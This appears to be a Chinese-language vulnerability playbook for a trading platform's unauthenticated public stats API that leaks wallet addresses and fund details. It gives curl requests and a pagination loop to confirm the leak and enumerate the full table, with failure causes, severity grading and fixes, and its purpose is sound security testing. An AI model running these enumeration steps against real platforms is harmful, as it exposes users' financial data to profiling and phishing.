# 交易所 /api/v2/public/ai-stats 系列：零鉴权分页导出全站钱包级资金数据

## 1. 前置条件
- 目标为自研交易平台（前端 SPA + 独立 API 域），存在 `/api/v2/public/` 统计接口。
- 无需账号、Cookie、Token；全程只读 GET。
- 必须直连：`curl --noproxy '*'`，带浏览器 UA。走本地代理会改源 IP / 返回代理页，造成假阴性。

## 2. 命中判据（一条请求）
```bash
curl -sS -D - --noproxy '*' -A "$ARTEX_UA" \
  'https://<TARGET>/api/v2/public/ai-stats/daily?from=2026-11-01T00:00:00Z&to=2026-11-09T00:00:00Z'
```
响应形如（HTTP/2 200，Content-Length ≈ 250 KB）：
```json
{"total":4191,"limit":500,"offset":0,"from":"2026-11-01","to":"2026-11-09",
 "rows":[{"wallet_address":"0x<REDACTED-40HEX>","date":"2026-11-01",
          "equity_usd":"579.23","net_capital_in_usd":"564.00","pnl_usd":"15.23",
          "deposits_usd":"0.00","withdrawals_usd":"0.00","bot_count":3}]}
```
三个要素同时出现即成立：**wallet_address**（全站用户身份）+ **资金字段**
（equity/net_capital_in/deposits/withdrawals）+ **total/limit/offset 分页元数据**（可整表遍历）。

## 3. 关联统计（把钱包变成可识别画像）
```bash
curl -sS --noproxy '*' -A "$ARTEX_UA" 'https://<TARGET>/api/v2/public/ai-stats'
# HTTP/2 200, ~27 KB, 100 行
# {"rows":[{"wallet_address":"0x<REDACTED-40HEX>","ai_net_pnl_usd":"1296.65",
#           "ai_trades":205,"ai_wr_pct":"70.7","bot_count":2}]}
```
两个接口共用 `wallet_address`，可拼出「地址 → 当日权益/净入金 → 累计 AI 盈亏/胜率/机器人数量」。

## 4. 全量遍历（只做到能定量即可，不要落全量数据集）
```bash
for off in $(seq 0 500 4500); do
  curl -sS --noproxy '*' -A "$ARTEX_UA" \
    "https://<TARGET>/api/v2/public/ai-stats/daily?from=<START>&to=<END>&limit=500&offset=$off" \
    -o "d_$off.json"
  jq -r '.rows|length' "d_$off.json"
done
```
本例 `total=4191`、`limit=500` → 9 页；去重后 491 个不同钱包。记录 total 与去重地址数即可证明规模。

## 5. 阴性对照（避免把「站点无鉴权」写错）
```bash
curl -sS -i --noproxy '*' 'https://<TARGET>/api/v2/auth/whoami'
# HTTP/2 401 {"type":"about:blank","title":"Unauthorized","status":401,
#             "detail":"Authentication required (no_session_cookie)"}
```
私有接口强制 session → 说明问题是 `/public` 数据面的**范围过大**（本该只给榜单字段，实际给了整表资金字段），
而不是全站鉴权缺失。写报告时按「未认证业务数据批量暴露 / 过度公开」定级，别写成「任意用户数据越权」。
（同一批资产若另有以 wallet_address 为身份的 IDOR，应单独成条，两者性质不同。）

## 6. 常见失败原因
1. **SPA 壳站打错域**：`app.<domain>` 往往只是壳，API 在 `traders.<domain>` / `api.<domain>`；先取
   `/config.js` 或主包 grep `VITE_.*API_DOMAIN`。
2. **不带时间窗**：`daily` 需要 `from`/`to`，缺省可能回空数组，误判为"没数据"。
3. **CDN 缓存**：响应可能是缓存对象，total 滞后；加 `t=<epoch>` 或换日期窗。
4. **limit 上限**：服务端可能把 limit 夹到 500，盲目传 5000 只会拿到 500 行，要靠 offset 翻页。
5. **只看到展示字段**：若 rows 里只有 display_name / pnl，说明这是正常公开榜，本条不成立。

## 7. 影响与修复
影响面：全站用户钱包地址 + 资金规模 + 出入金节奏 + 策略表现，可做用户画像、针对性钓鱼、
以及推断平台真实 AUM。修复：公开接口只返回排行榜必需的聚合字段（脱敏/截断地址、去掉 dollar 级明细），
按用户授权下发明细，并加限流与分页总量上限。